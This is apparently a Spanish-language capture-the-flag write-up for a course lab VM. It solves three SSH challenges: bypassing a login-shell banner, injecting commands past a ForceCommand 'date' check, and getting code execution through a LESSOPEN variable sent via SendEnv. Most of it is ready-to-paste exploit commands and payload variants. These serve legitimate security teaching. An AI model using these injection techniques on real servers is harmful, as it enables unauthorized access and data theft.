# F2 - Into the Box

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Esta categoría no está en el repo de referencia (NicoDeGiacomo/SEGINF-CHALLENGES) — se arma
> acá a medida que la resolvemos en vivo. Todo necesita la VM levantada (`10.168.192.7`).
>
> 📍 **Todo esto corre en Kali** salvo que se indique lo contrario.

---

## 1. Unauthorized

**Flag: `seclab{you m4y SurPrISE hOw M4NY TIMEs 7hi5 7rIvI4L TrICK W0rKs}`**

📍 **Kali, en `~/Descargas`.** La clave que da seclab se llama `alice_ecdsa` pero el contenido
es en realidad `ssh-ed25519` (el nombre del archivo no importa, `ssh` detecta el tipo solo).

```bash
chmod 0600 alice_ecdsa
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7
```

Al conectar tira un banner de "Unauthorized" y corta la conexión (`Connection to ... closed`)
antes de darte una shell. Ese cartel+exit suele estar en un script que solo corre al abrir una
shell **interactiva** de login (tipo `.bash_profile`/`.bashrc` con un `exit` al final) — no en el
login en sí. Pedile a SSH que ejecute un comando directo en vez de una shell interactiva, y ese
script ni se llega a correr:

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "whoami && ls -la ~"
```

```bash
ssh -p 2331 -i alice_ecdsa alice@10.168.192.7 "cat ~/*flag* 2>/dev/null"
```

> Si el `Connection refused` aparece antes de llegar al banner, es que el scenario de seclab no
> está "running" todavía — hay que iniciarlo desde la página (no alcanza con tener el passcode).

---

## 2. The Force be with You

**Flag: `seclab{tHis IS 4 Pr3mI3r Of a command injection, mOre CHaLLENGes Ar3 c0MiNg}`**

📍 **Kali, en `~/Descargas`.** `eve` configuró su SSH del lado del server con `ForceCommand`
apuntando a un script propio: cualquier comando que mandes por SSH se ignora y en su lugar corre
ese script, que solo deja pasar si le pedís exactamente `date`. La idea es que el script valida
el comando con algo tipo `[[ $SSH_ORIGINAL_COMMAND == date* ]]` y después lo ejecuta tal cual
(sin sanitizar) — si el comando empieza con `date` pero tiene un separador de shell después
(`;`, `&&`, `|`), el script lo deja pasar y el segundo comando también se ejecuta:

```bash
chmod 0600 eve_ecdsa
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; ls -la ~"
```

Con eso viendo el home, sacar el flag:

```bash
ssh -p 2331 -i eve_ecdsa eve@10.168.192.7 "date; cat ~/*flag* 2>/dev/null"
```

> Si `date; ...` no cuela, probar otros separadores de shell en el mismo lugar: `date && ...`,
> `date | ...`, o con substitución de comando tipo `` date `cat ~/flag` ``/`date $(cat ~/flag)`.

---

## 3. You Accept Too Much

📍 **Kali, en `~/Descargas`** (necesitás la clave `bob_ecdsa` que da seclab para este ejercicio).

El server tiene `AcceptEnv LESS*` en su `sshd_config`: eso le dice a sshd que acepte del cliente
cualquier variable de entorno que empiece con `LESS` (`LESSOPEN`, `LESSCLOSE`, `LESSPIPE`) y la
meta en el entorno de la sesión de login. El problema es que `LESSOPEN`/`LESSCLOSE` **son
comandos** — `less` los ejecuta como preprocesador/postprocesador de cualquier archivo que abra.
Si en algún momento de la sesión de bob (manual o automático, por ejemplo un script de bienvenida
que hace `less motd.txt`) se invoca `less`, lo que pusiste en `LESSOPEN` corre como shell.

Por default `ssh` NO manda esas variables aunque el server las acepte — hay que pedírselo
explícitamente con `SendEnv`.

> Confirmado: conectar como `bob` te tira **directo** a un `less` interactivo forzado (ves
> "The owls are not what they seem." y el prompt `(END)`), no hace falta disparar `less` a mano.
> Dentro de ese `less`, el escape de shell clásico (`!bash` + Enter) no abrió una shell — mostró
> la pantalla de ayuda, así que probablemente está deshabilitado (`LESSSECURE`). Por eso el
> camino es `LESSOPEN`, no el bang-escape.

Primero un diagnóstico mínimo para confirmar que la inyección de entorno realmente llega al
server — si funciona, en vez del texto de los búhos vas a ver la salida de `id`:

```bash
chmod 0600 bob_ecdsa
export LESSOPEN='|/usr/bin/id #%s'
ssh -p 2331 -i bob_ecdsa -o SendEnv="LESSOPEN LESSCLOSE LESSPIPE" bob@10.168.192.7
```

Si ves `uid=...(bob) gid=...`, confirmado — pasá al payload real:

```bash
export LESSOPEN='|/bin/sh -c "id; cat ~/*flag* 2>/dev/null; cat /home/*/*flag* 2>/dev/null" #%s'
export LESSCLOSE='/bin/true'
ssh -p 2331 -i bob_ecdsa -o SendEnv="LESSOPEN LESSCLOSE LESSPIPE" bob@10.168.192.7
```

Si en cambio seguís viendo "The owls are not what they seem." tal cual, la variable no está
llegando — probar escribiendo `LESSOPEN` con doble pipe (`||` en vez de `|`, variante del
formato que algunas versiones de `less` requieren) o revisar que `SendEnv` matchee contra
`AcceptEnv LESS*` del lado server (puede que el patrón real sea más restrictivo que `LESS*`).

> Dentro del `less` forzado solo se puede `q` (salir) o `h` (ayuda) — no hay prompt de comandos,
> así que no se puede diagnosticar desde ahí adentro. Hay que verificar desde afuera, antes de
> que la sesión caiga en el pager.

Diagnóstico: confirmar que el cliente **realmente manda** la variable (sin esto, da igual lo que
pruebes del lado del payload). Usamos `-T` para no quedar colgados en el pager interactivo:

```bash
export LESSOPEN='|/usr/bin/id #%s'
ssh -v -T -p 2331 -i bob_ecdsa -o SendEnv="LESSOPEN LESSCLOSE LESSPIPE" bob@10.168.192.7 < /dev/null 2>&1 | grep -i -E "sendenv|Sending env|debug1: Authenticated"
```

- Si **no aparece ninguna línea** `Sending env LESSOPEN...`: el cliente nunca la mandó — probar
  con `SetEnv` en vez de `SendEnv` (no depende de que la variable ya esté exportada localmente,
  la manda directo):
  ```bash
  ssh -p 2331 -i bob_ecdsa -o SetEnv='LESSOPEN=|/usr/bin/id #%s' bob@10.168.192.7
  ```
- Si la línea **sí aparece** pero igual ves los búhos: el cliente la mandó bien, el problema está
  del lado del server (`AcceptEnv` no matchea el nombre, o el proceso que corre `less` limpia el
  entorno antes de ejecutarlo — en ese caso esta vía puede estar cerrada y hay que buscar otro
  vector).
